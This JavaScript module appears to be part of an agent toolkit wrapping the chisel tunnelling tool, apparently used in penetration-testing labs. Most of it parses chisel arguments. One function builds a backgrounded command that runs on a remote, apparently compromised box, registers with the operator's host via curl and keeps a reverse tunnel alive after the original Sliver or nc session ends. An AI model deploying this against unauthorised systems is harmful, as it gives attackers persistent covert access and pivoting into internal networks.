/**
 * Parse the subset of `chisel server` / `chisel client` arguments that
 * pi-chisel needs to understand. Everything is pass-through semantics: the
 * parser never rewrites argv, it only extracts the structured facts the
 * daemon and the Pi tools care about (mode, port, tunnels, dest URL).
 *
 * Unknown flags are preserved in `argv` and, when they are known to take a
 * value, their value is skipped so positionals stay unambiguous.
 */

// Server flags that consume a value (chisel >= 1.9 long forms).
const SERVER_VALUE_FLAGS = new Set([
  "--port", "-p",
  "--auth", "--auth-file", "--auth-htpasswd",
  "--key", "--cert", "--key-file", "--cert-file",
  "--tls-min-version", "--tls-cipher",
  "--base-uri",
  "--max-conn-rate", "--max-conn-burst",
  "--proxy-bind", "--proxy-range",
  "--pidfile",
  "--log-level", "--log-format",
]);

// Server boolean flags (no value).
const SERVER_BOOL_FLAGS = new Set([
  "--reverse", "-R",
  "--socks5", "-5",
  "--auth-htpasswd" /* handled above when valued */,
  "--tls",
  "--noreverse",
  "--keepalive",
]);

// Client flags that consume a value.
const CLIENT_VALUE_FLAGS = new Set([
  "--auth",
  "--fingerprint",
  "--header",
  "--timeout",
  "--keepalive",
  "--max-retries",
  "--log-level", "--log-format",
  "--pidfile",
]);

// Client boolean flags (no value).
const CLIENT_BOOL_FLAGS = new Set([
  "--tls",
  "--no-control-msg",
]);

// Tunnel spec prefixes accepted as client positionals.
const TUNNEL_RE = /^([LR])(?::(\d+)|:(socks)):(?:([^:\s]+):(\d{1,5}))?$/i;
const BARE_SOCKS_RE = /^([LR]):socks$/i;
const DEST_RE = /^[a-z][a-z0-9+.-]*:\/\//i;

function classify(arg) {
  if (arg === "server") return "server";
  if (arg === "client") return "client";
  return undefined;
}

/**
 * @param {string[]} argv
 * @returns {{ mode: "server" | "client", argv: string[], port?: number,
 *   reverse?: boolean, socks5?: boolean, auth?: string, pidfile?: string,
 *   dest?: string, tunnels: Array<{ kind: "R" | "L", local_port?: number,
 *   socks?: boolean, remote_host?: string, remote_port?: number, spec: string }> }}
 */
export function parseChiselArgs(argvIn) {
  const argv = argvIn.slice();
  if (argv.length === 0) {
    throw new Error("chisel wrapper: no arguments (expected `server …` or `client …`)");
  }

  const mode = classify(argv[0]);
  if (!mode) {
    throw new Error(
      `chisel wrapper: first argument must be "server" or "client" (got "${argv[0]}")`,
    );
  }
  const rest = argv.slice(1);

  const out = {
    mode,
    argv: argvIn.slice(),
    tunnels: [],
  };

  const positionals = [];

  for (let i = 0; i < rest.length; i++) {
    const arg = rest[i];

    if (arg === "--") {
      positionals.push(...rest.slice(i + 1));
      break;
    }

    if (arg.startsWith("-") && arg !== "-") {
      const eq = arg.indexOf("=");
      const flag = eq === -1 ? arg : arg.slice(0, eq);
      const value = eq === -1 ? undefined : arg.slice(eq + 1);

      const valueFlag = mode === "server" ? SERVER_VALUE_FLAGS : CLIENT_VALUE_FLAGS;
      const boolFlag = mode === "server" ? SERVER_BOOL_FLAGS : CLIENT_BOOL_FLAGS;

      if (eq !== -1) {
        applyFlag(out, flag, value);
        continue;
      }
      if (valueFlag.has(flag)) {
        if (i + 1 >= rest.length) {
          throw new Error(`chisel wrapper: missing value for ${flag}`);
        }
        applyFlag(out, flag, rest[++i]);
        continue;
      }
      if (boolFlag.has(flag)) {
        applyFlag(out, flag, true);
        continue;
      }
      // Unknown flag: keep in argv. If it looks like it wants a value
      // (next arg is not a flag/positional-looking), we cannot know —
      // leave as-is; positionals are validated afterwards.
      continue;
    }

    positionals.push(arg);
  }

  if (mode === "client") {
    let destSeen = false;
    for (const pos of positionals) {
      if (!destSeen && (DEST_RE.test(pos) || /^[^:\s]+:\d+$/.test(pos)) && !TUNNEL_RE.test(pos)) {
        out.dest = pos;
        destSeen = true;
        continue;
      }
      const t = parseTunnelSpec(pos);
      if (t) {
        out.tunnels.push(t);
        continue;
      }
      throw new Error(`chisel wrapper: unrecognized client argument "${pos}"`);
    }
    if (!out.dest) {
      throw new Error("chisel wrapper: client mode requires a destination URL (e.g. http://10.10.15.211:9999)");
    }
  }

  return out;
}

function applyFlag(out, flag, value) {
  switch (flag) {
    case "--port":
    case "-p":
      out.port = Number(value);
      if (!Number.isInteger(out.port) || out.port < 1 || out.port > 65535) {
        throw new Error(`chisel wrapper: invalid port "${value}"`);
      }
      break;
    case "--reverse":
    case "-R":
      if (value !== true) out.reverse = String(value) !== "false";
      else out.reverse = true;
      break;
    case "--socks5":
    case "-5":
      out.socks5 = true;
      break;
    case "--auth":
      out.auth = String(value);
      break;
    case "--pidfile":
      out.pidfile = String(value);
      break;
    default:
      break; // pass-through only
  }
}

/**
 * @param {string} spec e.g. "R:3891:192.168.100.1:389", "R:socks", "L:8080:127.0.0.1:80"
 */
export function parseTunnelSpec(spec) {
  const bare = BARE_SOCKS_RE.exec(spec);
  if (bare) {
    return { kind: bare[1].toUpperCase(), socks: true, spec };
  }
  const m = TUNNEL_RE.exec(spec);
  if (!m) return undefined;
  const kind = m[1].toUpperCase();
  if (m[2] && String(m[2]).toLowerCase() === "socks") {
    return { kind, socks: true, spec };
  }
  return {
    kind,
    local_port: Number(m[2]),
    remote_host: m[4],
    remote_port: Number(m[5]),
    spec,
  };
}

/**
 * Build the one-shot command an agent runs on a remote box so that the
 * chisel client self-registers with the daemon's control channel and keeps
 * running even when the exec context (Sliver job, nc command) goes away.
 *
 * Registration uses curl when present; without curl it degrades to a plain
 * backgrounded chisel (tunnel works, registry does not learn about it —
 * `chisel_connect` mode=note exists for that case).
 *
 * `tunnels` are the tunnel specs ONLY. `auth` is separate (`user:pass`) and
 * becomes `--auth <user:pass>` on the client line — it must NOT ride inside
 * the tunnels array (that would pollute the register payload and put the
 * flag in the wrong argv position).
 *
 * @param {{ binary: string, dest: string, tunnels: string[], auth?: string,
 *   controlUrl: string, token: string, label?: string, logPath?: string }} p
 */
export function buildRemoteClientCommand(p) {
  const tunnels = p.tunnels.join(" ");
  const authArg = p.auth ? ` --auth ${p.auth}` : "";
  const log = p.logPath || "/tmp/pi-chisel-client.log";
  const payload = JSON.stringify({
    event: "register",
    dest: p.dest,
    tunnels: p.tunnels,
    label: p.label || "",
    source: "inline",
  });
  // The whole helper lives inside one outer single-quoted sh -c argument,
  // so embedded single quotes must use the '\'' escape (see sq()).
  const helper =
    `if command -v curl >/dev/null 2>&1; then ` +
    `curl -sS -m 5 -X POST "$PI_CHISEL_CONTROL" -H content-type:application/json ` +
    `-d "$PI_CHISEL_REGISTER" >/dev/null 2>&1 || true; fi`;
  const env =
    `PI_CHISEL_CONTROL=${sq(p.controlUrl)} ` +
    `PI_CHISEL_TOKEN=${sq(p.token)} ` +
    `PI_CHISEL_REGISTER=${sq(payload)}`;
  return (
    `nohup sh -c ` +
    sq(
      `(${env}; ${helper}; ` +
        `exec ${p.binary} client${authArg} ${p.dest} ${tunnels}) </dev/null >>${log} 2>&1 & echo $!`,
    ) +
    ` >/dev/null 2>&1`
  );
}

/** POSIX single-quote wrapper (escapes embedded single quotes). */
export function sq(s) {
  return `'${String(s).replace(/'/g, `'\\''`)}'`;
}

/**
 * Derive the box-facing control URL from the tunnel destination.
 *
 * The chisel server endpoint and the control channel live on the same host
 * (always kali), so the control URL is simply `http://<dest-host>:<port>/control`.
 * Keeping this derivation out of daemon config is deliberate: per-engagement
 * addresses (HTB tun0 and friends) change and must never be baked into a
 * unit file — the `dest` the agent passes already carries the right host.
 *
 * @param {string} dest e.g. "http://10.10.15.211:9999" or "10.10.15.211:9999"
 * @param {number} [port] control port advertised by the daemon (default 14442)
 * @returns {string | undefined}
 */
export function deriveControlUrl(dest, port = 14442) {
  const m = /^(?:[a-z][a-z0-9+.-]*:\/\/)?([^/:\s]+)/i.exec(String(dest || ""));
  if (!m) return undefined;
  return `http://${m[1]}:${port}/control`;
}
